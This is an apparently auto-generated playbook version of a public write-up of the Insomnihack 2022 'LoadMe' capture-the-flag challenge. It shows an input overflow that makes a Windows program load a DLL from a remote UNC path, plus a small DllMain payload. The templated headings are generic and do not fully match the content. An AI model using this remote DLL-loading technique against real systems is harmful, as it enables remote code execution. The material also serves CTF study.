# LoadMe

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FEF5B89EE68FD8C`
> Repository: p4-team/ctf
> Original path: 2022-01-29-insomnihack/loadme/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2022-01-29-insomnihack/loadme/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2022 01 29 Insomnihack
**Difficulty:** 

## Description

Public 2022 01 29 insomnihack write-up for LoadMe.

## Concept

Public 2022 01 29 insomnihack write-up for LoadMe.

## Objective

Reproduce the documented solution for LoadMe and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file, tcpdump

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nc loadme.insomnihack.ch 1337
██╗███╗   ██╗███████╗ ██████╗ ███╗   ███╗███╗   ██╗██╗    ██╗  ██╗ █████╗  ██████╗██╗  ██╗
██║████╗  ██║██╔════╝██╔═══██╗████╗ ████║████╗  ██║██║    ██║  ██║██╔══██╗██╔════╝██║ ██╔╝
██║██╔██╗ ██║███████╗██║   ██║██╔████╔██║██╔██╗ ██║██║    ███████║███████║██║     █████╔╝
██║██║╚██╗██║╚════██║██║   ██║██║╚██╔╝██║██║╚██╗██║██║    ██╔══██║██╔══██║██║     ██╔═██╗
██║██║ ╚████║███████║╚██████╔╝██║ ╚═╝ ██║██║ ╚████║██║    ██║  ██║██║  ██║╚██████╗██║  ██╗
╚═╝╚═╝  ╚═══╝╚══════╝ ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═══╝╚═╝    ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝

Welcome to the cookery recipe Generator:
Please give a comma-separated list of ingredients:
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
 cement,sand,gravel,water
< cement,sand,gravel,water
< Sorry, the kitchen is currently closed

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
 ,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
WARNING Unable to load the dll ,,,,,,,,,,,
CookeryRecipe.exe caused an Access Violation at location 000000005ED5D491 in module wow64.dll DEP violation at location 0000000000000000.

Registers:
eax=00000000 ebx=000b9020 ecx=2b3a867b edx=00000000 esi=000b90e0 edi=013ff944
eip=00000000 esp=013ff86c ebp=013ff968 iopl=0         nv up ei pl nz na pe nc
cs=0023  ss=002b  ds=002b  es=002b  fs=0053  gs=002b             efl=00010202

AddrPC   Params
00000000 00000000 000BA627 00000001
000B1750 00000018 017110A4 017110CC  CookeryRecipe.exe!main  [/work/src/CookeryRecipe.c @ 65]
000B1396 00000000 00000000 000B14C0  CookeryRecipe.exe!__tmainCRTStartup  [/usr/src/mxe/tmp-gcc-i686-w64-mingw32.static/gcc-11.2.0.build_/mingw-w64-v9.0.0/mingw-w64-crt/crt/crtexe.c @ 321]
73FB62C4 011A7000 2A057C0F 00000000  kernel32.dll!0x162c4
772B1B69 FFFFFFFF 772D33EE 00000000  ntdll.dll!0x61b69
772B1B34 000B14C0 011A7000 00000000  ntdll.dll!0x61b34

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
 ,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,\\live.sysinternals.com\tools\autorunsc.exe
< ,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,,\\live.sysinternals.com\tools\autorunsc.exe
< CookeryRecipe.exe caused an Access Violation at location 000000005ED5D491 in module wow64.dll DEP violation at location 0000000000000000.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```c
#include 

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved)
{
    system("dir");
    ExitProcess(1);
}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2022-01-29-insomnihack/loadme/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2022-01-29-insomnihack/loadme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
